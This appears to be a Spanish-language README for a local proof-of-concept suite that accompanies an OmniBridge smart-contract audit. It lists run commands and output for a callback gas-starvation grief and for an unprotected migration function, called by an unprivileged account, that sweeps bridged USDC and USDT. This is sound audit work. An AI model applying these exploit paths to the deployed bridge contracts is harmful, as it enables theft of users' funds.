# PoC suite — OmniBridge (local, sin fork ni RPC)

PoCs de los hallazgos de [`docs/audit-2026-11-second-pass.md`](../docs/audit-2026-11-second-pass.md).
Todo corre contra los contratos de este repositorio, compilados con **solc 0.7.5** (optimizer 200,
`evmVersion = istanbul`, los mismos settings que `foundry.toml`) y ejecutados en **ganache 7.9.2**.

## Preparación

```bash
cd poc
npm install          # solc 0.7.5, ganache 7.9.2, web3 1.3.1, @openzeppelin/contracts 3.2.2-solc-0.7
node make-prefix.js  # .build/src-prefix = contracts/ con el _receiverCallback que está desplegado (v6)
node compile.js      # artifacts-current.json + artifacts-prefix.json
```

## PoC 1 — gas starvation del callback (`_receiverCallback`)

```bash
node poc1.js prefix    # código de ForeignOmnibridge 0x8eB3b7D8…E347 (pre-fix)
node poc1.js current   # este repositorio (009202c)
```

Modela el AMB Foreign (`MessageProcessor._passMessage`): el llamante elige el gas que recibe el
mediador, precheck `gasleft()*63/64 > _gas`, `executeSignatures` registra el fallo y los `safe*`
revierten. Usa el `WETHOmnibridgeRouter` real.

Resultado con el código pre-fix:

```
  110000 revert   0          100          0              reverts
  115000 ok       100        0            0              GRIEF: WETH stranded in router, message burnt
  ...
  155000 ok       100        0            0              GRIEF: WETH stranded in router, message burnt
  160000 ok       0          0            100            delivered
   headerGas=115000 tx=ok relayedMessages=true messageCallStatus=true
   requestFailedMessageFix(msgId): REVERTED -> no rollback path for this message
```

Resultado con el código de este repo: no existe ventana de grief; el mediador revierte cuando el
callback no puede terminar y `requestFailedMessageFix` queda disponible
(`messageCallStatus=false`, `failedMessageReceiver` seteado, WETH intacto en el mediador).

## PoC 2 — `ForeignOmnibridge.migrateTo_3_3_0` sin control de acceso

```bash
node poc2.js
```

Despliega un mediador Foreign real detrás de `EternalStorageProxy`, coloca los mocks de USDC/USDT en
las direcciones que el código hardcodea (`0xA0b8…eB48`, `0xdAC1…1ec7`), puentea 10 M USDC y 3 M USDT
como haría un usuario, y llama `migrateTo_3_3_0(factory, impl)` desde un EOA sin rol:

```
  USDC moved to the attacker's contract: 7500000 USDC (was 0)
  USDT moved to the attacker's contract: 2250000 USDT
  mediatorBalance(USDC) accounting     : 10000000 USDC (unchanged)
  attacker EOA USDC after sweep        : 7500000 USDC
  second migrateTo_3_3_0 call          : reverted (one-shot flag already set)
  contrast, HomeOmnibridge.migrateTo_3_3_0 called by the same EOA:
      reverted: HomeOmnibridge.migrateTo_3_3_0 requires msg.sender == address(this)
```

`HomeOmnibridge.migrateTo_3_3_0` sí exige `msg.sender == address(this)`; el gemelo Foreign sólo tiene
el flag one-shot. La explotabilidad en producción depende de ese flag (§4.3 del informe).
